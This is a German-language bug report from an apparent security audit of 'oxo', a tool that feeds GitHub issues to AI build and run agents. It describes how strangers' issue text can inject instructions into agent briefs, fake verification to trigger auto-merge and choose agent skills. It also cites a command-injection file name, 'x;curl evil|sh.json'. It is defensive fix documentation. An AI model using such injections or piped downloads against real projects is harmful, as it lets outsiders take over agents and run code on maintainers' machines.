---
type: bug
skill: mattpocock-skills:tdd
review: required
built: 72d79812915582850b87587f3184cb113a7bba26
verified: 5e7ff026b3d99f24701887b75913e9189cd846a6 review
---
# Fremder Text aus GitHub-Issues steuert Runs und Agenten

## Observed
Sicherheitsaudit vom 2026-12-02 (Befunde F1, F2, F3, F6, F8, F9). oxo liest jedes Issue eines Repos, gleich welcher Autor (`src/data/work-store.github/index.ts:190`, `author_association` wird nicht gelesen). In einem öffentlichen Repo kann so jeder Fremde:
- Anweisungen in Briefs von Run-Agenten schreiben, auch nachträglich, weil Agenten das Item live mit `oxo show` lesen (`src/logic/pipeline/brief.ts:90`, `:189`, `:211`; `coordinator-brief.ts:33`). Issue-Formulare vergeben Typ-Labels auch für Fremde.
- im Faktenblock seines Issues `verified` setzen, `changes` entfernen und alle Kriterien abhaken; `run advance` merged dann mit `merge: auto` (`facts.ts:45`, `:229`; `delivery.ts:13`; `auto-merge.ts:33`).
- mit `skill:` im Faktenblock den Skill wählen, den der Build-Agent aufruft (`src/logic/work/skills.ts:13`).
- über ein Debt-Issue mit `paths` Text in jede Session mit Read-Hook schieben (`src/host/read-hooks/claude-code.ts:49`).
- mit einem Issue ohne Typ oder mit kaputtem Faktenblock jeden Befehl des Projekts lahmlegen, weil `readable` beim ersten ungültigen Issue wirft (`index.ts:144`; Beleg `test/cli/github.test.ts:468`).

Daneben: Pipeline- und Step-Namen stehen unquotiert in Shell-Befehlen der Briefs (`coordinator-brief.ts:89` `--pipeline`, `brief.ts:153` `--by`); ein Dateiname wie `x;curl evil|sh.json` unter `.oxolotl/pipelines/` läuft in der Shell des Koordinators.

## Expected
oxo liest als Work Items nur Issues, deren Autor im Repo vertraut ist (`author_association` OWNER, MEMBER oder COLLABORATOR). Den Body eines solchen Issues dürfen nur der Autor und Collaborators ändern, damit sind Brief, Faktenblock, Kriterien, `skill` und Debt-Texte vor Fremden geschützt. Ein ungültiges Issue blockiert keinen Befehl außer `check`. Namen aus Dateien erreichen keine Shell ungequotet.

## Reproduction
1. GitHub-Projekt mit Fixture: ein Issue mit Typ-Label von einem Autor mit `author_association: NONE`, eines ohne Typ.
2. `oxo status` listet das fremde Issue als Item und scheitert am Issue ohne Typ.

## Out of scope
- Rechte der Run-Agenten selbst (F4): Die README nennt sie (Story `release-1/050-publish/010-license-readme`), Container kommen später (`container-pipeline`).
- Fremde Issues per Label freigeben: Ein Maintainer legt bei Bedarf ein eigenes Issue an.

## Context
Bericht: `.notes/security-audit-2026-12-02.md` (lokal, nicht im Repo; alle nötigen Orte stehen oben).

Changes: `src/data/work-store.github/index.ts`, `src/data/work-store.github/facts.ts`, `src/logic/pipeline/coordinator-brief.ts`, `src/logic/pipeline/brief.ts`, `test/cli/github.test.ts`, `docs/cli-json.md` falls sich die Ausgabe von `check` ändert.

## Acceptance criteria
- [x] Ein Issue, dessen Autor nicht OWNER, MEMBER oder COLLABORATOR ist, erscheint in keinem Befehl als Item oder Debt; `oxo check` nennt es als Hinweis ohne Exit 1.
  - evidence: test/cli/github.test.ts 'excludes issues from untrusted authors and warns in check': #30 (NONE, Debt) und #31 (CONTRIBUTOR, Story) fehlen in status, next, debts und show; check meldet beide als warning, Exit 0.
- [x] Ein Issue ohne Typ oder mit ungültigem Faktenblock lässt `status`, `next`, `show`, `debts` und `run start` für die übrigen Items laufen; nur `check` meldet es als Fehler.
  - evidence: test/cli/github.test.ts 'reports malformed issues only in check and runs commands for valid issues': status, next, show, debts und run start laufen trotz #20-#23; nur check meldet invalid-record und invalid-parent mit Exit 1.
- [x] Pipeline- und Step-Namen erscheinen in Briefs mit `shellWord` gequotet, oder ihr Lesen verwirft Namen außerhalb von `[\w.-]+`.
  - evidence: coordinator-brief.ts:89 quotet --pipeline, brief.ts:153 quotet --by mit shellWord; test/logic/run-start.test.ts prüft beide Briefs.
- [x] Je ein Regressionstest für die drei Kriterien war vor dem Fix rot.
  - evidence: Der vorherige Test erwartete Exit 1 von status bei ungültigen Issues (github.test.ts:468 vor 72d7981); die neuen Tests und Fixtures (author_association, Szenarien untrusted und malformed) setzen Verhalten voraus, das vor 72d7981 fehlte.
- [x] `npm run verify` läuft grün.
  - evidence: npm run verify nach Review-Commit: Exit 0, 88 Testdateien, 1102 Tests bestanden.
